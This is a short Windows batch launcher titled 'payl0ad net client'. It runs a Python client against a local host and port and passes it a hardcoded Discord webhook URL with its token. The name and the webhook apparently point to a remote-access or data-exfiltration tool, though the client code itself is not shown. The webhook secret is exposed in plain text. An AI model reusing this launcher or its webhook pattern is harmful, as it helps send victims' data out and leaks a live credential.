@echo off
title payl0ad net client
cd /d "%~dp0"
set CLIENT_FILE=client.py
set HOST=127.0.0.1
set PORT=6767
set WEBHOOK=https://discord.com/api/webhooks/1587399355512651878/iTdvGb5IM26BYX6O2b3Bhcu7a-KoCWRx0m2s4DVwxzIrLpXIVYa0AWUdvko9rfZNkSht
python %CLIENT_FILE% --host %HOST% --port %PORT% --webhook "%WEBHOOK%"
pause
